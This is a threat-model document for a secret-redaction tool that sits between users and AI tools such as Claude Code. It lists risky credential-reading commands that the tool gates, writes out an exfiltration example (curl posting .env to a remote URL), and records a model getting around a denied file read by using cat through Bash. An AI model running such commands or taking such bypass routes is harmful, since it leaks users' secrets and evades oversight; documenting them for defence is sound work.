# Threat model

## What nymize is for

**Goal:** stop sensitive values (secrets, personal data, internal terms)
from reaching an AI provider **by accident**, when you paste text, logs or
files into an AI tool, or when an agent reads them on your behalf.

**Assumptions:**
- You and your machine are trusted. `nymize` protects your data from
  being sent out, not from you, from other local users, or from malware.
- The AI tool and its provider are not trusted with raw values.
- The model is not adversarial, but it is persistent: when one way to read
  a file is blocked, it tries another (verified: a denied Read was
  followed by `cat` through Bash).
- Repositories you clone are not fully trusted: their `.nymize.toml` can
  add rules, but cannot weaken protection without `nymize trust`.

**Not a goal:** stopping a determined insider, a compromised machine, or
a malicious agent that tries to get data out on purpose.

## What is covered

| Path to the provider | Protection |
|---|---|
| Text you clean with `nymize` (files, stdin, clipboard) | Detected values replaced before you paste the output. |
| Claude Code prompts | Blocked when they contain values at the redact level or above; you choose to send the cleaned copy or the original. |
| Files mentioned with `@` in a prompt | Scanned with the prompt (they skip the tool hooks). |
| Claude Code tool output (Bash, Read, Grep, WebFetch, MCP, …, also in subagents) | Rewritten before the model sees it; the transcript keeps only the rewritten version. |
| Reads of files with critical values (private keys) | Denied before the read. |
| Risky commands (`env`, `printenv`, `cat .env`, `kubectl get secret`, `aws configure export-credentials`, …) | Ask first (deny at strict); output is redacted anyway. |
| A rewrite that Claude Code silently ignores (wrong output shape) | The PostToolBatch check sees the raw value and stops the turn before the next model call. |
| A missing or failing `nymize` | Prompts and tool calls are blocked; tool output is withheld (`fail_mode = closed`, the default). |
| A project file that tries to weaken protection | Ignored until `nymize trust`; asked again after every change. |

## Known gaps

**Detection**
- Detection is pattern-based. Values with no recognizable format, key
  name or context are missed: a password typed alone on a line, a
  customer name not in `[terms]`, personal data in free text (names,
  addresses, health information).
- Generic high-entropy strings are low confidence: at the default level
  they are only flagged, not replaced.
- Encodings other than base64, URL-encoding and hex (for example gzip,
  encryption or a custom encoding) are not decoded.
- Images, PDFs and other binary files are not scanned (no OCR).
- Very long tokens in streams are scanned in windows; a value split
  across a window boundary can be missed.

**Claude Code** (verified on 2.1.334 and 2.1.335; see
[claude-code.md](claude-code.md))
- Prompts cannot be rewritten by a hook, only blocked. Sending the
  cleaned version means pasting it.
- A prompt you resend with `nymize:allow ` is sent and stored as written.
- A slash command with a secret argument is written to
  `~/.claude/history.jsonl` before the hook can block it.
- In headless mode (`claude -p`), a blocked prompt was stored once in the
  session transcript. In interactive mode it was not.
- Tool output is redacted **after** the tool ran. Anything the command
  did is done: `curl -d @.env https://…` sends the file without printing
  it. Use the Claude Code sandbox and network rules for this; Bash
  permission rules are not a security boundary.
- If the PostToolBatch check stops a turn, the raw output is already in
  the session transcript. Use `/rewind` (or `/clear`) before continuing,
  or it is sent with the next message.
- Claude Code's own telemetry, logs and hooks of other plugins may see
  tool output before nymize rewrites it.
- Output of `!` commands you run yourself is added to the conversation;
  whether it goes through the tool hooks is not verified, so treat it as
  unredacted.
- Plugins cannot ship permission rules. Without `nymize setup claude-code`,
  Claude can try to read secret files, and only the hooks stand in the way.

**Local storage**
- The vault holds the original values, encrypted with a key in the OS
  keychain, or in a 0600 key file when no keychain is available. Anyone
  who can read your files and that key can read the vault.
- The keychain protects the key at rest (encrypted, locked when you are
  logged out, never in a backup as plain text), not from other programs
  running as you: on Linux any of them can ask the Secret Service, and on
  macOS the key is stored by Apple's `security` tool, so any program that
  runs `security find-generic-password` gets it without a prompt.
- Safe-list hashes are plain SHA-256: a short or guessable value can be
  recovered by trying candidates.
- The clipboard (when used) holds the cleaned prompt, which contains no
  raw values.
- Redacting the clipboard (the macOS app, `--clipboard`) replaces what you
  copied, but a clipboard manager or Universal Clipboard may already have
  synced the original.

## Testing that backs this

- Generated corpus with recall and precision gates in CI (`cargo xtask
  eval --check`), and an informational comparison with gitleaks.
- A leak test runs every corpus sample through every command and output
  mode and fails if a raw value appears where it should not.
- Snapshot tests of every hook event against payloads captured from
  Claude Code, and a manual end-to-end checklist in
  [claude-code.md](claude-code.md).
- Property tests: `unredact(redact(x)) == x`, and streaming matches
  whole-document output. A trust test checks that an untrusted project
  file that tries every weakening setting never yields fewer or weaker
  findings than no project file.
